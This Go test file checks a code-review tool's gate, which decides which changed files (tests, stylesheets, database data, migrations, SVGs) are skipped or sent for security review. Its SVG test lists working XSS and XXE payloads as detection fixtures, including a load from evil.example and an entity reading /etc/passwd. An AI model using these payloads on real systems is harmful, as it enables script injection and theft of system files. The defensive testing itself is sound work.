// TestInert_TestSupportFiles: test-tree SUPPORT files (page objects, helpers,
// fixtures, harness config) are dropped even though enry.IsTest — which matches on the
// FILE name — does not see them. Measured gap: a customer corpus egressed 41 such
// files, among them a totp.helper.ts and an auth.constants.ts of throwaway credentials.
func TestInert_TestSupportFiles(t *testing.T) {
	testOnly := []string{
		// Playwright / Cypress support trees, relative and (gitless fallback) absolute.
		"apps/frontend/admin-app/e2e/page-objects/login.page.ts",
		"apps/frontend/admin-app/e2e/helpers/totp.helper.ts",
		"apps/frontend/admin-app/e2e/helpers/auth.constants.ts",
		"apps/frontend/admin-app/e2e/fixtures/base-test.ts",
		"apps/frontend/admin-app/e2e/auth.setup.ts",
		"cypress/support/commands.js", "e2e/spec.ts",
		"/Users/dev/projects/app/apps/frontend/merchant-app/e2e/page-objects/create-order.page.ts",
		`win\proj\e2e\helpers\auth.helper.ts`,
		"libs/frontend/ui-web/src/lib/context-menu/__tests__/helpers.ts",
		// Bare tests/ and test/ DIRECTORIES on a relative path (LEO-528): the file-name
		// matchers see none of these, and they were 3.6% of reviewed files in production.
		"tests/job-email.ts", "tests/lib/spine-conformance.ts", "test/helpers.ts",
		"src/tests/registry.ts", "data/dbt/tests/assert_x.sql", `win\proj\tests\ops.ts`,
		// Harness config.
		"libs/backend/utils/tsconfig.spec.json", "dev/phpunit/phpunit.xml",
		"jest.setup.ts", "playwright.config.ts", "tests/conftest.py",
		// PHPUnit naming (enry covers *Test.java, not the PHP convention).
		"src/Test/Unit/Observer/Checkout/SubmitBeforeTest.php",
		"dev/fixtures/Tradeaze/DevFixtures/Test/Unit/Model/FixtureSpecTest.php",
		"src/Model/OrderTestCase.php",
	}
	for _, p := range testOnly {
		if !inert(transcript.Change{FilePath: p, AddedText: "await page.goto(url);"}) {
			t.Errorf("inert(%q) = false, want true (test-only support file)", p)
		}
	}
	// Guard rail — the segment list must not swallow first-party source: a basename merely
	// ENDING in the letters must not match, `test`/`tests` as a FILE name is not a directory,
	// and on an ABSOLUTE path (the gitless fallback) a `test` ancestor must not drop the
	// whole project under it.
	reviewable := []string{
		"src/latest.php", "src/Attest.php", "libs/e2eutils/src/index.ts",
		"src/app/order/order.router.ts", "src/protest/handler.go", "src/testing/harness.go",
		"src/tests", "cmd/test",
		"/Users/dev/test/proj/src/app.ts", "/home/me/tests/proj/handler.go", `C:\test\proj\app.py`,
	}
	for _, p := range reviewable {
		if inert(transcript.Change{FilePath: p, AddedText: "db.query(userInput)"}) {
			t.Errorf("inert(%q) = true, want false (first-party source must stay reviewable)", p)
		}
	}
}

// TestInert_SVGActiveContent: an SVG is reviewable because it can carry a script, so
// the gate keeps every SVG that shows active content and drops only the decorative
// ones. This replaces the old premise that a big generated SVG is caught by the
// long-line heuristic — measured against customer corpora, that held for 2 of 10.
func TestInert_SVGActiveContent(t *testing.T) {
	// Active content in any form → reviewable. These are the SVG-XSS shapes.
	active := []string{
		`<svg><script>alert(1)</script></svg>`,
		`<svg onload="alert(1)"><rect/></svg>`,
		`<svg><rect onmouseover = "steal()"/></svg>`,
		`<svg><a href="javascript:alert(1)"><text>x</text></a></svg>`,
		`<svg><foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><img src=x onerror=1></body></foreignObject></svg>`,
		`<svg><use href="https://evil.example/x.svg#a"/></svg>`,
		`<svg><image xlink:href="data:text/html;base64,PHN2Zz4="/></svg>`,
		`<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg>&xxe;</svg>`,
		`<svg><set attributeName="href" to="javascript:alert(1)"/></svg>`,
	}
	for _, body := range active {
		if inert(transcript.Change{FilePath: "assets/logo.svg", FullContent: body}) {
			t.Errorf("inert(svg) = true, want false (active content must stay reviewable): %.60s", body)
		}
	}
	// Decorative geometry, however large, carries nothing to review. leo-globe.svg is
	// 196 KB with a longest line of 107 chars, so the long-line heuristic never fires.
	big := strings.Repeat(`  <path d="M10 10 L20 20 Z" fill="#3b82f6"/>`+"\n", 4000)
	decorative := []string{
		`<svg viewBox="0 0 24 24"><path d="M4 4h16v16H4z"/></svg>`,
		`<svg xmlns="http://www.w3.org/2000/svg">` + big + `</svg>`,
		`<svg><g id="layer1"><circle cx="5" cy="5" r="4" stroke="#000"/></g></svg>`,
	}
	for _, body := range decorative {
		if !inert(transcript.Change{FilePath: "assets/logo.svg", FullContent: body}) {
			t.Errorf("inert(svg) = false, want true (decorative, no active content): %.60s", body)
		}
	}
	// A word merely CONTAINING "on" before an "=" is not an event handler.
	if inert(transcript.Change{FilePath: "a.svg", FullContent: `<svg version="1.1" pattern-notation="x"><rect/></svg>`}) != true {
		t.Error("inert(svg) = false, want true (version=/notation= are not on<name>= handlers)")
	}
	// An empty body proves nothing, so it must not be treated as inert.
	if svgWithoutActiveContent(transcript.Change{FilePath: "a.svg"}) {
		t.Error("svgWithoutActiveContent(empty) = true, want false (nothing to prove inertness with)")
	}
}

// TestInert_Stylesheets: stylesheets are presentation, and no corpus rule targets one,
// so sending them is pure cost (13.5% of one customer's egressed bytes). Component
// files that merely CONTAIN styles are not stylesheets and stay reviewable.
func TestInert_Stylesheets(t *testing.T) {
	for _, p := range []string{
		"leotrace-website/css/v4/home.css", "packages/design-system/src/components.css",
		"src/styles/planner.scss", "src/a.sass", "src/b.less", "src/c.styl", "src/d.pcss",
	} {
		if !inert(transcript.Change{FilePath: p, AddedText: ".a{color:red}"}) {
			t.Errorf("inert(%q) = false, want true (stylesheet)", p)
		}
	}
	// Guard rail: components carry logic alongside their styles.
	for _, p := range []string{
		"src/App.vue", "src/Card.svelte", "src/pages/index.astro",
		"src/theme.ts", "src/styles.js", "src/css.go",
	} {
		if inert(transcript.Change{FilePath: p, AddedText: "fetch(userControlledUrl)"}) {
			t.Errorf("inert(%q) = true, want false (component/source, not a stylesheet)", p)
		}
	}
}

func TestInert_DatabaseDataAndToolArtifacts(t *testing.T) {
	// Arrange
	drop := []string{
		"mongo-data/collection-0-8412.wt", "mongo-data/WiredTiger", "pgdata/base/16384/1259",
		"pgdata/PG_VERSION", "mysql/app/users.ibd", "redis/appendonly.aof", "app.db-wal",
		".main.go.swp", ".main.go.swo", "app.pid", "tsconfig.tsbuildinfo", "web/tsconfig.app.tsbuildinfo",
		".eslintcache", "web/.stylelintcache", ".coverage", "coverage/lcov.info", "reports/app.lcov",
		"coverage/coverage-final.json", "coverage/coverage-summary.json",
		"Heap-20261008.heapsnapshot", "CPU-20261008.cpuprofile", "java_pid4242.hprof",
		"cpu.pprof", "app.prof", "crash.dmp", "crash.mdmp",
		"gen/api_pb.js", "gen/api_grpc_pb.d.ts", "lib/model.freezed.dart", "pkg/apis/v1/zz_generated.deepcopy.go",
	}

	for _, p := range drop {
		// Act
		got := inert(transcript.Change{FilePath: p, AddedText: "os.system(payload)"})

		// Assert
		if !got {
			t.Errorf("inert(%q) = false, want true", p)
		}
	}
}

func TestNotInert_DatabaseAndToolArtifactLookalikes(t *testing.T) {
	// Arrange
	keep := []string{
		"app/journal/models.py", "src/database/connection.ts", "db/functions/001_users.sql",
		"src/pid.go", "src/process_pid.py", "src/profile.ts", "src/prof.py", "src/swap.go",
		"src/coverage/policy.py", "src/coverage.ts", "lib/lcov.js", "src/eslintcache.ts",
		"tsconfig.json", "src/heapsnapshot.ts", "src/dump.go", "src/binlog_parser.go",
		"src/wiredtiger_stats.go", "src/db_connect.ts", "src/router.dart", "pkg/apis/v1/types.go",
	}

	for _, p := range keep {
		// Act
		got := inert(transcript.Change{FilePath: p, AddedText: "os.system(payload)"})

		// Assert
		if got {
			t.Errorf("inert(%q) = true, want false (hand-authored source)", p)
		}
	}
}

// Native Supabase CLI SQL is reviewed on changed turns; other migrations still
// need their existing exclusion unless the project opts in to Prisma.
func TestInert_Migrations(t *testing.T) {
	code := "create policy p on t using (true);\ngrant all on t to anon;\n"
	if inert(transcript.Change{FilePath: "supabase/migrations/20261013130832_open_policy.sql", AddedText: code}) {
		t.Error("a Supabase CLI migration must be reviewed")
	}
	if inert(transcript.Change{FilePath: "supabase/migrations/20261013130832_baseline.sql", AddedText: code}) {
		t.Error("a versioned Supabase baseline migration must be reviewed")
	}
	if !inert(transcript.Change{FilePath: "supabase/migrations/20261013130832_dump.sql", AddedText: code}) {
		t.Error("an explicitly named dump must remain excluded")
	}
	if !inert(transcript.Change{FilePath: "supabase/migrations/20261013130832_baseline_backup.sql", AddedText: code}) {
		t.Error("a non-exact baseline filename must remain excluded")
	}
	if !inert(transcript.Change{FilePath: "apps/backup/supabase/migrations/20261013130832_baseline.sql", AddedText: code}) {
		t.Error("an archived baseline must remain excluded")
	}
	if !inert(transcript.Change{FilePath: "prisma/migrations/20260921120000_polymorphic/migration.sql", AddedText: code}) {
		t.Error("a Prisma migration must be inert")
	}
	if inert(transcript.Change{FilePath: "supabase/functions/private/research_claim.sql", AddedText: code}) {
		t.Error("a plpgsql function is application logic and must be reviewed")
	}
}

func TestRun_SupabasePrismaScope(t *testing.T) {
	repo := t.TempDir()
	changes := []transcript.Change{
		{RepoRoot: repo, FilePath: "apps/shop/prisma/migrations/20261013130832_policy/migration.sql", AddedText: "grant select on bookings to anon;"},
		{RepoRoot: repo, FilePath: "apps/billing/prisma/migrations/20261013130832_policy/migration.sql", AddedText: "grant select on invoices to anon;"},
		{RepoRoot: repo, FilePath: "apps/shop/supabase/migrations/20261013130832_policy.sql", RemovedText: "revoke select on bookings from anon;"},
	}
	if got := Run(changes); !reflect.DeepEqual(got, changes[2:]) {
		t.Fatalf("without an opt-in the gate kept %+v", got)
	}

	optIn := `{"supabase_prisma_migrations":["apps/shop/prisma/migrations"]}`
	if err := os.WriteFile(filepath.Join(repo, projectconfig.FileName), []byte(optIn), 0o600); err != nil {
		t.Fatal(err)
	}
	d := wire.NewFileDecisions()
	got := Run(changes, d)
	if len(got) != 2 || got[0].FilePath != changes[0].FilePath || got[1].FilePath != changes[2].FilePath {
		t.Fatalf("scoped gate kept %+v", got)
	}
	if d.Counts["relevance:sent"] != 2 || d.Counts["relevance:prisma_scope_missing"] != 1 {
		t.Fatalf("file decisions = %+v", d.Counts)
	}
	// A fix turn and `leoprevent exec` ask for no report. The opt-in counts there too (LEO-1382).
	if !reflect.DeepEqual(got, Run(changes)) {
		t.Fatal("without a report the gate ignores the opt-in")
	}
}

// The session's own repository has a folder billing/. Another checkout is called billing, so the
// same turn labels its files billing/ too. Only that checkout opted in (LEO-1382).
func TestRun_PrismaOptInCountsForItsOwnRepositoryOnly(t *testing.T) {
	portal, billing := t.TempDir(), t.TempDir()
	optIn := `{"supabase_prisma_migrations":["prisma/migrations"]}`
	if err := os.WriteFile(filepath.Join(billing, projectconfig.FileName), []byte(optIn), 0o600); err != nil {
		t.Fatal(err)
	}
	got := Run([]transcript.Change{
		{RepoRoot: portal, FilePath: "billing/prisma/migrations/20261013130832_policy/migration.sql", AddedText: "grant select on bookings to anon;"},
		{RepoRoot: billing, RepoDir: "billing", FilePath: "billing/prisma/migrations/20261014130832_policy/migration.sql", AddedText: "grant select on invoices to anon;"},
	})
	if len(got) != 1 || got[0].RepoRoot != billing {
		t.Fatalf("the gate kept %+v", got)
	}
}

// A fix check leaves out what a review skips for its name, except a migration and code in a folder
// that projects have themselves. What a review skips for its text can be the fix, so that goes
// (LEO-1381).
func TestAFixCheckLeavesOutWhatAReviewSkipsForItsName(t *testing.T) {
	longLine := "const logo = '" + strings.Repeat("x", maxHandAuthoredLineLen) + "';\nexport const allowed = (n) => ALLOWED.has(n);\n"
	cases := []struct {
		reason string
		change transcript.Change
		want   bool
	}{
		{"", transcript.Change{FilePath: "app.py", AddedText: "run(ALLOWED)"}, false},
		{"", transcript.Change{FilePath: "docs/.vscode/settings.json", AddedText: "{}"}, false},
		{"", transcript.Change{FilePath: "OrderController.php", AddedText: "    #[IsGranted('ORDER_VIEW', subject: 'order')]"}, false},
		{"comments_only", transcript.Change{FilePath: "routes.php", AddedText: "// Route::get('/debug', DebugController::class);"}, false},
		{"generated", transcript.Change{FilePath: "lib/guard.ts", AddedText: longLine, FullContent: longLine}, false},
		{"passive_svg", transcript.Change{FilePath: "logo.svg", AddedText: "<svg></svg>"}, false},
		{"generated_or_binary", transcript.Change{FilePath: "firmware.image", AddedText: "a\x00b"}, false},
		{"migration", transcript.Change{FilePath: "db/migrate/20261222090000_unique_email.rb", AddedText: "add_index :users, :email, unique: true"}, false},
		{"prisma_scope_missing", transcript.Change{FilePath: "prisma/migrations/20261222090000_policy/migration.sql", AddedText: "create policy p on t;"}, false},
		{"vendored", transcript.Change{FilePath: "src/env/policy.py", AddedText: "def allowed(name): return name in NAMES"}, false},
		{"vendored", transcript.Change{FilePath: `src\external\env\policy.py`, AddedText: "def allowed(name): return name in NAMES"}, false},
		{"vendored", transcript.Change{FilePath: "src/env/migrations/20261222090000_policy.sql", AddedText: "create policy p on t;"}, false},
		{"vendored", transcript.Change{FilePath: "src/external/readme.md", AddedText: "# Notes"}, true},
		{"vendored", transcript.Change{FilePath: "vendor/deps/client.go", AddedText: "package deps"}, true},
		{"vendored", transcript.Change{FilePath: "build/out.js", AddedText: "run()"}, true},
		{"vendored", transcript.Change{FilePath: "build/migrations/20261222090000_policy.sql", AddedText: "create policy p on t;"}, true},
		{"migration", transcript.Change{FilePath: "build/db/migrate/20261222090000_policy.rb", AddedText: "add_index :users, :email, unique: true"}, false},
		{"vendored", transcript.Change{FilePath: ".github/scripts/migrations/20261222090000_policy.sql", AddedText: "create policy p on t;"}, true},
		{"vendored", transcript.Change{FilePath: ".vscode/launch.json", AddedText: "{}"}, true},
		{"inert_extension", transcript.Change{FilePath: "docs/notes.md", AddedText: "# Notes"}, true},
		{"lockfile", transcript.Change{FilePath: "package-lock.json", AddedText: "{}"}, true},
		{"test", transcript.Change{FilePath: "tests/app_test.py", AddedText: "def test_run(): pass"}, true},
		{"editor_backup", transcript.Change{FilePath: "app.py~", AddedText: "run(name)"}, true},
		{"tool_data", transcript.Change{FilePath: "docs/export.json", AddedText: "{}"}, true},
		{"tool_data", transcript.Change{FilePath: ".claude/skills/report.html", AddedText: "<p>"}, true},
		{"tool_data", transcript.Change{FilePath: "web/lcov.info", AddedText: "TN:"}, true},
		{"generated", transcript.Change{FilePath: "api/orders.pb.go", AddedText: "package api"}, true},
		{"generated_or_binary", transcript.Change{FilePath: "Main.feature.cs", AddedText: "class Main {}"}, true},
	}
	for _, tc := range cases {
		if got, _ := exclusionReason(tc.change, false); got != tc.reason {
			t.Errorf("%s: a review skips it for %q, want %q", tc.change.FilePath, got, tc.reason)
		}
		if got := pathgate.HoldsNoFix(tc.change.FilePath); got != tc.want {
			t.Errorf("%s (%s): HoldsNoFix = %v, want %v", tc.change.FilePath, tc.reason, got, tc.want)
		}
	}
}
